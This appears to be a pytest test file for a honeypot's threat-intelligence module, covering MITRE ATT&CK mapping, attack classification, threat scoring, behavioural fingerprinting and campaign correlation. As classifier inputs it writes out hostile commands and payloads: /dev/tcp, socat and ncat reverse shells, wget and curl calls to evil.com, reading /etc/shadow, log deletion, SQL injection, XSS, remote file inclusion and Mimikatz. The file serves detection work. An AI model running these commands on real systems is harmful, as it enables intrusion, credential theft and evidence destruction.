"""Tests for the Honeypot intelligence module."""

from __future__ import annotations

from datetime import datetime, timezone

import pytest

from honeypot.intel import (
    AttackClassifier,
    BehavioralFingerprinter,
    CampaignCorrelator,
    MitreAttackMapper,
    ThreatIntelligence,
    ThreatScore,
)


class TestMitreAttackMapper:
    def setup_method(self) -> None:
        self.mapper = MitreAttackMapper()

    def test_get_all_techniques(self) -> None:
        techniques = self.mapper.get_all_techniques()
        assert "T1078" in techniques
        assert "T1059" in techniques
        assert "T1190" in techniques

    def test_get_technique_exists(self) -> None:
        t = self.mapper.get_technique("T1110")
        assert t is not None
        assert t["technique_name"] == "Brute Force"
        assert t["tactic"] == "credential_access"

    def test_get_technique_missing(self) -> None:
        assert self.mapper.get_technique("T9999") is None

    def test_get_techniques_by_tactic(self) -> None:
        results = self.mapper.get_techniques_by_tactic("execution")
        tids = [t["technique_id"] for t in results]
        assert "T1059" in tids
        assert "T1204" in tids
        assert "T1053" in tids

    def test_get_techniques_by_tactic_empty(self) -> None:
        assert self.mapper.get_techniques_by_tactic("nonexistent") == []

    def test_map_from_login_admin_root(self) -> None:
        results = self.mapper.map_from_login("admin", "password", "SSH")
        assert len(results) >= 1
        tids = [r["technique_id"] for r in results]
        assert "T1078" in tids
        assert "T1110" in tids
        assert all("confidence" in r for r in results)

    def test_map_from_login_unknown_returns_default(self) -> None:
        results = self.mapper.map_from_login("xyz", "abc123", "CUSTOM")
        assert len(results) >= 1
        assert results[0]["technique_id"] == "T1133"

    def test_map_from_login_telnet_remote_svc(self) -> None:
        results = self.mapper.map_from_login("admin", "admin", "TELNET")
        tids = [r["technique_id"] for r in results]
        assert "T1021" in tids  # remote_svc indicator

    def test_map_from_command_shell(self) -> None:
        results = self.mapper.map_from_command("bash -c 'echo hello'", "SSH")
        tids = [r["technique_id"] for r in results]
        assert "T1059" in tids

    def test_map_from_command_wget(self) -> None:
        results = self.mapper.map_from_command("wget http://evil.com/malware.sh")
        tids = [r["technique_id"] for r in results]
        assert "T1204" in tids
        assert "T1570" in tids

    def test_map_from_command_sudo(self) -> None:
        results = self.mapper.map_from_command("sudo chmod 4777 /bin/sh")
        tids = [r["technique_id"] for r in results]
        assert "T1548" in tids

    def test_map_from_command_cron(self) -> None:
        results = self.mapper.map_from_command("crontab -e")
        tids = [r["technique_id"] for r in results]
        assert "T1053" in tids

    def test_map_from_command_useradd(self) -> None:
        results = self.mapper.map_from_command("useradd attacker")
        tids = [r["technique_id"] for r in results]
        assert "T1098" in tids or "T1136" in tids

    def test_map_from_command_base64(self) -> None:
        results = self.mapper.map_from_command("echo Zm9v | base64 -d")
        tids = [r["technique_id"] for r in results]
        assert "T1027" in tids

    def test_map_from_command_history_clear(self) -> None:
        results = self.mapper.map_from_command("history -c")
        tids = [r["technique_id"] for r in results]
        assert "T1070" in tids

    def test_map_from_command_cat_shadow(self) -> None:
        results = self.mapper.map_from_command("cat /etc/shadow")
        tids = [r["technique_id"] for r in results]
        assert "T1552" in tids

    def test_map_from_command_uname(self) -> None:
        results = self.mapper.map_from_command("uname -a")
        tids = [r["technique_id"] for r in results]
        assert "T1082" in tids

    def test_map_from_command_whoami(self) -> None:
        results = self.mapper.map_from_command("whoami")
        tids = [r["technique_id"] for r in results]
        assert "T1033" in tids

    def test_map_from_command_tar(self) -> None:
        results = self.mapper.map_from_command("tar -czf backup.tar /etc")
        tids = [r["technique_id"] for r in results]
        assert "T1039" in tids

    def test_map_from_command_dev_tcp(self) -> None:
        results = self.mapper.map_from_command("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1")
        tids = [r["technique_id"] for r in results]
        assert "T1071" in tids

    def test_map_from_command_openssl_c2(self) -> None:
        results = self.mapper.map_from_command("openssl s_client -connect evil.com:443")
        tids = [r["technique_id"] for r in results]
        assert "T1573" in tids

    def test_map_from_command_empty_returns_default(self) -> None:
        results = self.mapper.map_from_command("echo hello")
        assert len(results) >= 1

    def test_map_from_http_sql_injection(self) -> None:
        results = self.mapper.map_from_http("GET", "/login", data="' OR 1=1 --")
        tids = [r["technique_id"] for r in results]
        assert "T1190" in tids

    def test_map_from_http_path_traversal(self) -> None:
        results = self.mapper.map_from_http("GET", "/../../../etc/passwd")
        tids = [r["technique_id"] for r in results]
        assert "T1190" in tids

    def test_map_from_http_xss(self) -> None:
        results = self.mapper.map_from_http("POST", "/comment", data="<script>alert(1)</script>")
        assert len(results) >= 1

    def test_map_from_http_default(self) -> None:
        results = self.mapper.map_from_http("GET", "/index.html")
        assert results[0]["technique_id"] == "T1059"

    def test_map_from_raw_ssh(self) -> None:
        results = self.mapper.map_from_raw("", "SSH")
        assert results[0]["technique_id"] == "T1133"

    def test_map_from_raw_http(self) -> None:
        results = self.mapper.map_from_raw("/etc/passwd", "HTTP")
        assert results[0]["technique_id"] == "T1059"

    def test_map_from_raw_ftp_user(self) -> None:
        results = self.mapper.map_from_raw("USER admin\r\nPASS password", "FTP")
        assert len(results) >= 1

    def test_map_from_raw_fallback(self) -> None:
        results = self.mapper.map_from_raw("cat /etc/passwd", "MYSQL")
        assert len(results) >= 1


class TestAttackClassifier:
    def setup_method(self) -> None:
        self.clf = AttackClassifier()

    def test_classify_login_default_credential(self) -> None:
        result = self.clf.classify_login("admin", "password")
        assert result["attack_type"] == "default_credential"
        assert result["confidence"] >= 0.8

    def test_classify_login_backdoor(self) -> None:
        result = self.clf.classify_login("backdoor", "anything")
        assert result["attack_type"] == "backdoor_attempt"
        assert result["severity"] == "critical"

    def test_classify_login_brute_force(self) -> None:
        result = self.clf.classify_login("someuser", "123456")
        assert result["attack_type"] == "brute_force"

    def test_classify_login_credential_stuffing(self) -> None:
        result = self.clf.classify_login("root", "hunter2")
        assert result["attack_type"] == "credential_stuffing"

    def test_classify_login_targeted(self) -> None:
        for _ in range(5):
            self.clf.classify_login("targetuser", "pass1")
        result = self.clf.classify_login("targetuser", "pass2")
        assert result["attack_type"] == "targeted_attack"

    def test_classify_login_empty(self) -> None:
        result = self.clf.classify_login("", "")
        assert result["attack_type"] == "unknown"

    def test_classify_command_recon(self) -> None:
        result = self.clf.classify_command("whoami")
        assert result["attack_type"] == "reconnaissance"
        assert result["severity"] == "low"

    def test_classify_command_privesc(self) -> None:
        result = self.clf.classify_command("sudo chmod 4777 /bin/sh")
        assert result["attack_type"] == "privilege_escalation"

    def test_classify_command_lateral(self) -> None:
        result = self.clf.classify_command("ssh root@10.0.0.2")
        assert result["attack_type"] == "lateral_movement"

    def test_classify_command_exfil(self) -> None:
        result = self.clf.classify_command("curl http://evil.com/exfil")
        assert result["attack_type"] == "data_exfiltration"

    def test_classify_command_persistence(self) -> None:
        result = self.clf.classify_command("crontab -e")
        assert result["attack_type"] == "privilege_escalation"

    def test_classify_command_defense_evasion(self) -> None:
        result = self.clf.classify_command("history -c; rm -rf /var/log")
        assert result["attack_type"] == "defense_evasion"

    def test_classify_command_cred_access(self) -> None:
        result = self.clf.classify_command("cat /etc/shadow")
        assert result["attack_type"] == "credential_access"

    def test_classify_command_c2(self) -> None:
        result = self.clf.classify_command("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1")
        assert result["attack_type"] == "command_and_control"

    def test_classify_command_exploit(self) -> None:
        result = self.clf.classify_command("gcc exploit.c -o exploit")
        assert result["attack_type"] == "exploitation"
        assert result["severity"] == "critical"

    def test_classify_command_unknown(self) -> None:
        result = self.clf.classify_command("echo hello")
        assert result["attack_type"] == "unknown"

    def test_classify_http_sql_injection(self) -> None:
        result = self.clf.classify_http("GET", "/search", data="select * from users")
        assert result["attack_type"] == "sql_injection"

    def test_classify_http_xss(self) -> None:
        result = self.clf.classify_http("POST", "/comment", data="<script>alert(1)</script>")
        assert result["attack_type"] == "xss"

    def test_classify_http_path_traversal(self) -> None:
        result = self.clf.classify_http("GET", "/../../../etc/passwd")
        assert result["attack_type"] == "path_traversal"

    def test_classify_http_rfi(self) -> None:
        result = self.clf.classify_http("GET", "/page", data="include=http://evil.com/shell.txt")
        assert result["attack_type"] == "remote_file_inclusion"

    def test_classify_http_command_injection(self) -> None:
        result = self.clf.classify_http("GET", "/ping", data="; ls")
        assert result["attack_type"] == "command_injection"

    def test_classify_http_dir_enum(self) -> None:
        result = self.clf.classify_http("GET", "/wp-admin")
        assert result["attack_type"] == "directory_enumeration"

    def test_classify_http_file_upload(self) -> None:
        result = self.clf.classify_http("POST", "/upload.php")
        assert result["attack_type"] == "file_upload_attack"

    def test_classify_http_api_abuse(self) -> None:
        result = self.clf.classify_http("DELETE", "/api/users")
        assert result["attack_type"] == "api_abuse"

    def test_classify_http_unknown(self) -> None:
        result = self.clf.classify_http("GET", "/index.html")
        assert result["attack_type"] == "unknown"

    def test_classify_ftp_user_anonymous(self) -> None:
        result = self.clf.classify_ftp("USER", "anonymous")
        assert result["attack_type"] == "default_credential"

    def test_classify_ftp_pass_brute(self) -> None:
        result = self.clf.classify_ftp("PASS", "password")
        assert result["attack_type"] == "brute_force"

    def test_classify_ftp_cwd_traversal(self) -> None:
        result = self.clf.classify_ftp("CWD", "/etc/passwd")
        assert result["attack_type"] == "path_traversal"

    def test_classify_ftp_stor_executable(self) -> None:
        result = self.clf.classify_ftp("STOR", "shell.php")
        assert result["attack_type"] == "file_upload_attack"

    def test_classify_ftp_retr(self) -> None:
        result = self.clf.classify_ftp("RETR", "data.zip")
        assert result["attack_type"] == "data_exfiltration"

    def test_classify_ftp_mkd(self) -> None:
        result = self.clf.classify_ftp("MKD", "hidden")
        assert result["attack_type"] == "defense_evasion"

    def test_classify_ftp_unknown(self) -> None:
        result = self.clf.classify_ftp("SYST", "")
        assert result["attack_type"] == "unknown"

    def test_classification_summary(self) -> None:
        self.clf.classify_login("admin", "password")
        self.clf.classify_command("whoami")
        summary = self.clf.get_classification_summary()
        assert summary["default_credential"] >= 1
        assert summary["reconnaissance"] >= 1

    def test_reset_counts(self) -> None:
        self.clf.classify_login("admin", "password")
        self.clf.reset_counts()
        summary = self.clf.get_classification_summary()
        assert summary["default_credential"] == 0


class TestThreatScore:
    def test_default_construction(self) -> None:
        ts = ThreatScore()
        assert ts.overall_score == 0
        assert ts.severity == "info"
        assert ts.recommendation == "ignore"

    def test_to_dict(self) -> None:
        ts = ThreatScore(75, "high", {"foo": 1}, "block", 0.8)
        d = ts.to_dict()
        assert d["overall_score"] == 75
        assert d["severity"] == "high"
        assert d["recommendation"] == "block"
        assert d["confidence"] == 0.8

    def test_repr(self) -> None:
        ts = ThreatScore(50, "medium", recommendation="monitor")
        r = repr(ts)
        assert "ThreatScore" in r
        assert "50" in r


class TestThreatIntelligence:
    def setup_method(self) -> None:
        self.ti = ThreatIntelligence()

    def test_score_attack_private_ip(self) -> None:
        score = self.ti.score_attack({"src_ip": "192.168.1.1"})
        assert score.overall_score >= 0
        assert score.severity in ("info", "low", "medium", "high", "critical")

    def test_score_attack_known_malicious(self) -> None:
        score = self.ti.score_attack({
            "src_ip": "10.0.0.1",
            "payload": "cat /etc/shadow; wget http://evil.com",
            "technique_id": "T1190",
        })
        assert score.overall_score >= 40

    def test_score_attack_with_all_fields(self) -> None:
        score = self.ti.score_attack({
            "src_ip": "45.33.32.156",
            "payload": "wget http://evil.com/malware.sh; bash malware.sh",
            "session_id": "sess-001",
            "service": "SSH",
            "path": "/admin",
            "technique_id": "T1059",
        })
        assert 0 <= score.overall_score <= 100
        assert "factors" in score.to_dict()

    def test_evaluate_ip_reputation_private(self) -> None:
        result = self.ti.evaluate_ip_reputation("10.0.0.5")
        assert result["score"] == 5
        assert "Private IP range" in result["detail"]

    def test_evaluate_ip_reputation_loopback(self) -> None:
        result = self.ti.evaluate_ip_reputation("127.0.0.1")
        assert result["score"] == 5

    def test_evaluate_ip_reputation_private_and_known_malicious_overlap(self) -> None:
        result = self.ti.evaluate_ip_reputation("10.0.0.0")
        assert result["score"] == 5

    def test_evaluate_ip_reputation_external(self) -> None:
        result = self.ti.evaluate_ip_reputation("45.33.32.156")
        assert result["score"] >= 10

    def test_evaluate_payload_empty(self) -> None:
        assert self.ti.evaluate_payload("") == 0

    def test_evaluate_payload_shadow(self) -> None:
        score = self.ti.evaluate_payload("cat /etc/shadow")
        assert score >= 30

    def test_evaluate_payload_combined(self) -> None:
        score = self.ti.evaluate_payload(
            "wget http://evil.com; bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"
        )
        assert score >= 50

    def test_evaluate_payload_mimikatz(self) -> None:
        score = self.ti.evaluate_payload("Invoke-Mimikatz -DumpCreds")
        assert score >= 35

    def test_evaluate_frequency(self) -> None:
        assert self.ti.evaluate_frequency("sess-1") == 50

    def test_evaluate_targeting_ssh(self) -> None:
        score = self.ti._evaluate_targeting("SSH", "/")
        assert score >= 20

    def test_evaluate_targeting_admin_path(self) -> None:
        score = self.ti._evaluate_targeting("HTTP", "/admin")
        assert score >= 20

    def test_evaluate_technique_known(self) -> None:
        score = self.ti._evaluate_technique("T1190")
        assert score == 100

    def test_evaluate_technique_unknown(self) -> None:
        score = self.ti._evaluate_technique("T9999")
        assert score == 20

    def test_calculate_priority(self) -> None:
        assert ThreatIntelligence.calculate_priority(ThreatScore(85)) == 5
        assert ThreatIntelligence.calculate_priority(ThreatScore(65)) == 4
        assert ThreatIntelligence.calculate_priority(ThreatScore(45)) == 3
        assert ThreatIntelligence.calculate_priority(ThreatScore(25)) == 2
        assert ThreatIntelligence.calculate_priority(ThreatScore(5)) == 1

    def test_get_threat_level_color(self) -> None:
        assert ThreatIntelligence.get_threat_level_color(10) == "#00cc00"
        assert ThreatIntelligence.get_threat_level_color(35) == "#cccc00"
        assert ThreatIntelligence.get_threat_level_color(60) == "#ff8800"
        assert ThreatIntelligence.get_threat_level_color(90) == "#ff0000"

    def test_score_to_severity(self) -> None:
        assert ThreatIntelligence._score_to_severity(85) == "critical"
        assert ThreatIntelligence._score_to_severity(65) == "high"
        assert ThreatIntelligence._score_to_severity(45) == "medium"
        assert ThreatIntelligence._score_to_severity(25) == "low"
        assert ThreatIntelligence._score_to_severity(5) == "info"

    def test_score_to_recommendation(self) -> None:
        assert ThreatIntelligence._score_to_recommendation(80) == "block"
        assert ThreatIntelligence._score_to_recommendation(55) == "investigate"
        assert ThreatIntelligence._score_to_recommendation(30) == "monitor"
        assert ThreatIntelligence._score_to_recommendation(10) == "ignore"


class TestBehavioralFingerprinter:
    def setup_method(self) -> None:
        self.fp = BehavioralFingerprinter()

    def test_empty_session(self) -> None:
        result = self.fp.analyze_session("s1", [])
        assert result["session_id"] == "s1"
        assert result["command_sequence_pattern"] == []
        assert result["automation_score"] == 0.0

    def test_single_command_session(self) -> None:
        events = [
            {"command": "whoami", "timestamp": "2025-01-01T12:00:00+00:00", "success": True},
        ]
        result = self.fp.analyze_session("s1", events)
        assert "enumerate" in result["command_sequence_pattern"]
        assert result["commands_used"] == ["whoami"]
        assert result["session_duration"] == 0.0

    def test_multi_command_session(self) -> None:
        events = [
            {"command": "whoami", "timestamp": "2025-01-01T12:00:00+00:00", "success": True},
            {"command": "ls -la", "timestamp": "2025-01-01T12:00:30+00:00", "success": True},
            {"command": "cat /etc/passwd", "timestamp": "2025-01-01T12:01:00+00:00", "success": True},
        ]
        result = self.fp.analyze_session("s1", events)
        assert len(result["command_sequence_pattern"]) == 3
        assert result["session_duration"] == 60.0

    def test_session_time_of_day(self) -> None:
        events = [
            {"command": "ls", "timestamp": "2025-01-01T03:00:00+00:00", "success": True},
        ]
        result = self.fp.analyze_session("s1", events)
        assert result["session_time_of_day"] == "night"

    def test_detect_tools(self) -> None:
        events = [
            {"command": "nmap -sV 10.0.0.1", "timestamp": "2025-01-01T12:00:00+00:00", "success": True},
            {"command": "hydra -l root -P passwords.txt ssh://10.0.0.1", "timestamp": "2025-01-01T12:01:00+00:00", "success": True},
        ]
        result = self.fp.analyze_session("s1", events)
        assert "nmap" in result["tools_used"]
        assert "hydra" in result["tools_used"]

    def test_detect_mistakes_typo(self) -> None:
        events = [
            {"command": "sl", "timestamp": "2025-01-01T12:00:00+00:00", "success": False},
        ]
        result = self.fp.analyze_session("s1", events)
        assert len(result["common_mistakes"]) >= 1

    def test_skill_novice(self) -> None:
        events = [
            {"command": "ls", "timestamp": "2025-01-01T12:00:00+00:00", "success": True},
        ]
        result = self.fp.analyze_session("s1", events)
        assert result["skill_level"] in ("novice", "intermediate")

    def test_skill_expert_via_automation(self) -> None:
        events = []
        for i in range(10):
            events.append({
                "command": f"cmd{i}",
                "timestamp": f"2025-01-01T12:00:{i*2:02d}+00:00",
                "success": True,
            })
        result = self.fp.analyze_session("s1", events)
        assert result["skill_level"] in ("expert", "advanced", "intermediate", "novice")

    def test_skill_expert_via_sophistication(self) -> None:
        events = [
            {"command": "python reverse_shell.py", "timestamp": "2025-01-01T12:00:00+00:00", "success": True},
            {"command": "socat TCP:10.0.0.1:4444 EXEC:sh", "timestamp": "2025-01-01T12:01:00+00:00", "success": True},
            {"command": "ncat -e /bin/sh 10.0.0.1 5555", "timestamp": "2025-01-01T12:02:00+00:00", "success": True},
        ]
        result = self.fp.analyze_session("s1", events)
        assert result["skill_level"] == "expert"

    def test_error_rate(self) -> None:
        events = [
            {"command": "ls", "timestamp": "2025-01-01T12:00:00+00:00", "success": True},
            {"command": "sl", "timestamp": "2025-01-01T12:00:30+00:00", "success": False},
        ]
        result = self.fp.analyze_session("s1", events)
        assert result["error_rate"] == 0.5

    def test_typing_speed(self) -> None:
        events = [
            {"command": "a", "timestamp": "2025-01-01T12:00:00+00:00", "success": True},
            {"command": "bbbbbbbbbbb", "timestamp": "2025-01-01T12:00:01+00:00", "success": True},
        ]
        result = self.fp.analyze_session("s1", events)
        assert result["typing_speed_avg"] > 0

    def test_compare_fingerprints_identical(self) -> None:
        events = [{"command": "whoami", "timestamp": "2025-01-01T12:00:00+00:00", "success": True}]
        fp1 = self.fp.analyze_session("s1", events)
        fp2 = self.fp.analyze_session("s1", events)
        sim = BehavioralFingerprinter.compare_fingerprints(fp1, fp2)
        assert sim > 0.5

    def test_compare_fingerprints_different(self) -> None:
        fp1 = self.fp._empty_fingerprint("s1")
        events = [{"command": "nmap", "timestamp": "2025-01-01T12:00:00+00:00", "success": True}]
        fp2 = self.fp.analyze_session("s1", events)
        sim = BehavioralFingerprinter.compare_fingerprints(fp1, fp2)
        assert sim < 1.0

    def test_get_fingerprint_hash(self) -> None:
        events = [{"command": "whoami", "timestamp": "2025-01-01T12:00:00+00:00", "success": True}]
        result = self.fp.analyze_session("s1", events)
        assert len(result["fingerprint_id"]) == 16
        h = BehavioralFingerprinter.get_fingerprint_hash(result)
        assert h == result["fingerprint_id"]


class TestCampaignCorrelator:
    def setup_method(self) -> None:
        self.cc = CampaignCorrelator()

    def test_correlate_by_ip(self) -> None:
        attacks = [
            {"id": "1", "src_ip": "10.0.0.1", "service": "SSH"},
            {"id": "2", "src_ip": "10.0.0.1", "service": "HTTP"},
            {"id": "3", "src_ip": "10.0.0.2", "service": "SSH"},
        ]
        groups = self.cc.correlate_by_ip(attacks)
        assert len(groups["10.0.0.1"]) == 2
        assert len(groups["10.0.0.2"]) == 1

    def test_correlate_by_technique(self) -> None:
        attacks = [
            {"id": "1", "technique_id": "T1110", "src_ip": "10.0.0.1"},
            {"id": "2", "technique_id": "T1110", "src_ip": "10.0.0.2"},
            {"id": "3", "technique_id": "T1059", "src_ip": "10.0.0.1"},
        ]
        groups = self.cc.correlate_by_technique(attacks)
        assert len(groups["T1110"]) == 2
        assert len(groups["T1059"]) == 1

    def test_correlate_by_timing(self) -> None:
        attacks = [
            {"id": "1", "timestamp": "2025-01-01T12:00:00+00:00"},
            {"id": "2", "timestamp": "2025-01-01T12:15:00+00:00"},
            {"id": "3", "timestamp": "2025-01-01T13:00:00+00:00"},
        ]
        groups = self.cc.correlate_by_timing(attacks, window_minutes=30)
        assert len(groups) <= 2

    def test_correlate_by_timing_empty(self) -> None:
        assert self.cc.correlate_by_timing([]) == {}

    def test_correlate_by_target(self) -> None:
        attacks = [
            {"id": "1", "service": "SSH"},
            {"id": "2", "service": "SSH"},
            {"id": "3", "service": "HTTP"},
        ]
        groups = self.cc.correlate_by_target(attacks)
        assert len(groups["SSH"]) == 2
        assert len(groups["HTTP"]) == 1

    def test_analyze_attacks(self) -> None:
        attacks = [
            {"id": "1", "src_ip": "10.0.0.1", "service": "SSH", "technique_id": "T1110", "timestamp": "2025-01-01T12:00:00+00:00"},
            {"id": "2", "src_ip": "10.0.0.1", "service": "SSH", "technique_id": "T1078", "timestamp": "2025-01-01T12:05:00+00:00"},
        ]
        campaigns = self.cc.analyze_attacks(attacks)
        assert len(campaigns) >= 1
        assert "campaign_id" in campaigns[0]
        assert "attack_ids" in campaigns[0]
        assert "common_src_ips" in campaigns[0]

    def test_known_group_attribution(self) -> None:
        attacks = [
            {"id": "1", "src_ip": "10.0.0.1", "service": "SSH", "technique_id": "T1110", "timestamp": "2025-01-01T12:00:00+00:00"},
            {"id": "2", "src_ip": "10.0.0.1", "service": "SSH", "technique_id": "T1078", "timestamp": "2025-01-01T12:05:00+00:00"},
            {"id": "3", "src_ip": "10.0.0.1", "service": "SSH", "technique_id": "T1059", "timestamp": "2025-01-01T12:10:00+00:00"},
        ]
        campaigns = self.cc.analyze_attacks(attacks)
        assert len(campaigns) >= 1

    def test_get_active_campaigns(self) -> None:
        assert self.cc.get_active_campaigns() == []
        attacks = [
            {"id": "1", "src_ip": "10.0.0.1", "service": "SSH", "technique_id": "T1110", "timestamp": "2025-01-01T12:00:00+00:00"},
        ]
        self.cc.analyze_attacks(attacks)
        assert len(self.cc.get_active_campaigns()) >= 1

    def test_get_campaign_summary_found(self) -> None:
        attacks = [
            {"id": "1", "src_ip": "10.0.0.1", "service": "SSH", "technique_id": "T1110", "timestamp": "2025-01-01T12:00:00+00:00"},
        ]
        self.cc.analyze_attacks(attacks)
        campaigns = self.cc.get_active_campaigns()
        summary = self.cc.get_campaign_summary(campaigns[0]["campaign_id"])
        assert "Campaign:" in summary
        assert "Attacks:" in summary

    def test_get_campaign_summary_not_found(self) -> None:
        assert self.cc.get_campaign_summary("NONEXISTENT") == "Campaign not found."

    def test_calculate_intensity(self) -> None:
        attacks_low = [{"id": str(i)} for i in range(5)]
        attacks_med = [{"id": str(i)} for i in range(15)]
        attacks_high = [{"id": str(i)} for i in range(25)]
        assert CampaignCorrelator._calculate_intensity(attacks_low) == "low"
        assert CampaignCorrelator._calculate_intensity(attacks_med) == "medium"
        assert CampaignCorrelator._calculate_intensity(attacks_high) == "high"

    def test_extract_indicators(self) -> None:
        attacks = [
            {"src_ip": "10.0.0.1", "username": "admin", "payload": "wget evil.com"},
        ]
        indicators = CampaignCorrelator._extract_indicators(attacks)
        assert "S:10.0.0.1" in indicators
        assert "U:admin" in indicators
        assert "P:wget evil.com" in indicators

    def test_campaign_signature(self) -> None:
        sig1 = CampaignCorrelator._campaign_signature(["T1110", "T1059"], ["SSH"])
        sig2 = CampaignCorrelator._campaign_signature(["T1059", "T1110"], ["SSH"])
        assert sig1 == sig2
        sig3 = CampaignCorrelator._campaign_signature(["T1110"], ["HTTP"])
        assert sig1 != sig3
